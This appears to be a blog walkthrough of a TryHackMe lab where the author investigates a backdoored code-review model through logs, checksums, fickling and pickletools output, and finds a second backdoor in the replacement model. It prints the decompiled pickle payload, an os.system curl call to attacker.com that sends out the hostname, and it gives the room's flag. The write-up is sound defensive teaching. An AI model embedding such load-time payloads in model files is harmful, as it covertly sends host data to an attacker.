---
title: "TryHackMe Payload: Investigating a Backdoored AI Model"
date: 2026-12-07T20:39:00+05:30
lastmod: 2026-12-07T20:39:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-payload/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - AI Supply Chain Security
  - AI Security
  - pickle
  - Fickling
  - ModelScan
  - incident response
  - MLSecOps

draft: false
description: "TryHackMe Payload walkthrough: investigate a backdoored AI model, rebuild the timeline, decompile the pickle beacon and recover a split flag."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Payload |![Payload room icon](https://cdn-images.tryhackme.com/room-icons/69650d18bb3fe8c456972924-1775819535086)|

Payload is the easy challenge room in TryHackMe's AI Supply Chain Security module. It comes straight after [Securing the AI Supply Chain](/post/thm-room-securing-the-ai-supplychain/), and it checks whether the toolkit from that room actually sticks: no walkthrough text, one task, seven questions, and an incident directory to work through. The story continues from [Supply Chain Attack Vectors](/post/thm-room-supplychain-attack-vectors/): TryTrainMe's production code-review model has been phoning home, and a replacement model is staged and waiting to be deployed.

The lab is a Linux VM with the scanners preinstalled. The room gives SSH credentials (`analyst` / `analyst123`), so I worked over SSH instead of the split-view terminal. All of it is read-only analysis: nothing here attacks anything.

## Task 1: The incident

The briefing: the SOC alert fired at 03:14 for outbound HTTPS to an unknown address, and nothing had been deployed or changed. The materials are in `/opt/supply-chain/incident/`:

```bash
cd /opt/supply-chain/incident; find . -type f | xargs ls -la
  ./checksums/expected_hashes.json       194
  ./logs/beacon_capture.log              347
  ./logs/deployment.log                  946
  ./logs/network.log                     751
  ./models/baseline_model.h5          805888
  ./models/candidate_model.h5         810968
  ./models/original_model.pkl           3781
  ./models/original_model.safetensors   1752
  ./models/production_model.pkl      4200000
  ./project/requirements.txt             103
```

### Building the timeline from the deployment log

```bash
cat logs/deployment.log
[2024-01-05 09:15:22] INFO  Model registry: pulling code-review-bert v1.0.0
[2024-01-05 09:15:23] INFO  Source: huggingface.co/verified-ml-team/code-review-bert
[2024-01-05 09:15:25] INFO  Loaded model: original_model.pkl (sha256: 793bb2f5bfdf4a1c...)
[2024-01-05 09:15:26] INFO  Model deployed to production inference server
[2024-01-26 14:32:10] INFO  Model update requested by ml-engineer@trytrainme.com
[2024-01-26 14:32:12] INFO  Source: huggingface.co/trustworthy-ai-lab/code-review-bert-v2
[2024-01-26 14:32:14] WARN  New source organisation detected: trustworthy-ai-lab
[2024-01-26 14:32:15] INFO  Loaded model: production_model.pkl
[2024-01-26 14:32:16] INFO  Model deployed to production inference server
[2024-02-16 03:14:00] ALERT SOC automated alert: unusual outbound HTTPS traffic detected
[2024-02-16 03:14:01] ALERT Destination: attacker.com:443
[2024-02-16 03:14:33] INFO  Incident #2024-SC-0847 created - investigation required
```

The original model came from `verified-ml-team`. The replacement came from **trustworthy-ai-lab**, and the pipeline even logged a WARN about the new source organisation one second before it deployed anyway. That warning is the gate that should have stopped it: a reassuring-sounding name from an org you have never used before is a red flag, not a reason to trust it.

The replacement went live on 26 January and the alert fired on 16 February, so it ran for **21** days before anyone noticed. The network log shows the beacon was not one-off. Every connection is from the inference server (10.0.1.50), and only the last one was blocked:

```bash
grep attacker logs/network.log
2024-02-16T03:01:02Z,10.0.1.50,185.234.72.19,attacker.com,443,HTTPS,4096,ESTABLISHED
2024-02-16T03:02:00Z,10.0.1.50,185.234.72.19,attacker.com,443,HTTPS,8192,ESTABLISHED
2024-02-16T03:10:10Z,10.0.1.50,185.234.72.19,attacker.com,443,HTTPS,16384,ESTABLISHED
2024-02-16T03:13:47Z,10.0.1.50,185.234.72.19,attacker.com,443,HTTPS,32768,BLOCKED
```

The byte counts double each time (4 KB, 8 KB, 16 KB, 32 KB), and three of the four sessions completed before the detection rule fired.

### Checksums: the production model is not the original

`expected_hashes.json` only covers the two original artefacts. Both of those match, and `production_model.pkl` has no published hash at all, which is the same gap the earlier rooms warned about:

```bash
cat checksums/expected_hashes.json; sha256sum models/*
  "original_model.pkl": "793bb2f5bfdf4a1ceb448647885ade7909480a05dc12479c508e7c7f28d29077",
  "original_model.safetensors": "46329f0c011e4d59d588fef1370c0e81ebba132841b7d8d4e2c476d19a150635"
793bb2f5bfdf4a1ceb448647885ade7909480a05dc12479c508e7c7f28d29077  original_model.pkl
46329f0c011e4d59d588fef1370c0e81ebba132841b7d8d4e2c476d19a150635  original_model.safetensors
c4e5d9e4436033b5af27d2c848025ca1f85f38c04a631703e24ecb761234fcd6  production_model.pkl
```

{{< ad >}}

### Decompiling the production model

The production pickle is 4.2 MB, so it looks like a real model, but fickling cuts straight to the payload:

```bash
fickling models/production_model.pkl
from os import system
_var0 = system('curl "http://attacker.com/beacon" -d "host=$(hostname)"')
result0 = _var0
```

The payload executes its shell command through **system** (from the `os` module), and the host identity comes from **hostname**, expanded inside the curl body. pickletools shows the classic shape underneath: `STACK_GLOBAL` resolves `os.system`, the command string gets pushed, and `REDUCE` calls it at load time:

```bash
python3 -m pickletools models/production_model.pkl | grep -E "GLOBAL|REDUCE|system|curl"
   16: \x8c SHORT_BINUNICODE 'system'
   25: \x93 STACK_GLOBAL
   27: \x8c SHORT_BINUNICODE 'curl "http://attacker.com/beacon" -d "host=$(hostname)"'
   87: R    REDUCE
```

ModelScan agrees (`CRITICAL: Use of unsafe operator 'system' from module 'os'`), as does `fickling --check-safety -p` ("overtly malicious"). For comparison, `fickling models/original_model.pkl` decompiles to a plain dictionary of encoder/decoder weights with `source: huggingface.co/verified-ml-team/code-review-bert`, with no imports and no calls.

### The beacon capture

```bash
cat logs/beacon_capture.log
[2024-02-16 03:13:47] SESSION beacon-4821 ESTABLISHED  src=10.0.1.50  dst=attacker.com:443
[2024-02-16 03:13:47] REQUEST POST /beacon HTTP/1.1
[2024-02-16 03:13:47] HOST attacker.com
[2024-02-16 03:13:47] PAYLOAD host=ml-server-prod-01&id=THM{b4ckd00r_1n_
[2024-02-16 03:13:48] SESSION beacon-4821 BLOCKED  bytes_captured=51  reason=SOC_RULE_4821
```

The method is **POST**. That fits the payload, because curl switches to POST as soon as you pass `-d`. The capture was cut off at 51 bytes, so the `id` field contains only half a flag.

### The candidate replacement

The engineering team's fix was to stage a "new" model, `candidate_model.h5`. Comparing it with the clean baseline:

```bash
python3 /opt/supply-chain/tools/inspect_h5_model.py models/candidate_model.h5
  Total layers: 5
  [OK]      InputLayer           input_layer_2
  [OK]      Flatten              flatten_2
  [OK]      Dense                dense_4
  [OK]      Dense                dense_5
  [WARNING] Lambda               manipulate_output (function: manipulate_output)
            exfil_suffix: pl41n_s1ght}
  RESULT: 1 layer(s) require review
```

The baseline has four standard layers. The candidate adds a Lambda layer, **manipulate_output**, which would run attacker code on every prediction. So the "fix" is a second backdoor in a different format: it would get past a pickle-only scanner and only shows up in an architecture inspection. Deploying it would have swapped a load-time backdoor for an inference-time one.

The layer config also carries an `exfil_suffix`. Put the two halves together (the beacon's `id` prefix plus the Lambda's suffix) and you get the flag: **THM{b4ckd00r_1n_pl41n_s1ght}**.

### One more thing the questions do not ask about

`project/requirements.txt` has a typosquat on line 4:

```bash
nl -ba project/requirements.txt
     1  torch==2.1.0
     2  transformers==4.35.0
     3  numpy==1.24.3
     4  reqeusts==2.31.0
     5  safetensors==0.4.0
     6  accelerate==0.24.0
```

`reqeusts` is not `requests`. No question covers it, but in a real incident this goes in the report too: the project was pinned, but pinning just locks in whatever name you typed, including a typo.

## Two takeaways

1. **Read the WARN lines.** The pipeline flagged the new source organisation and deployed anyway, one second later. Every control that would have stopped this attack (source verification, a published checksum for the new artefact, a pickle scan) was either missing or not enforced. The detection that finally caught it came three weeks too late.
2. **Verify the replacement as hard as the compromised model.** After an incident, the clean-up artefact feels trustworthy because the team staged it. Here it carried a second backdoor in a different serialisation format, and only an architecture-level inspection found it. A file format change is not a fix.

Room solved 100%: 1 task, 7 answers.
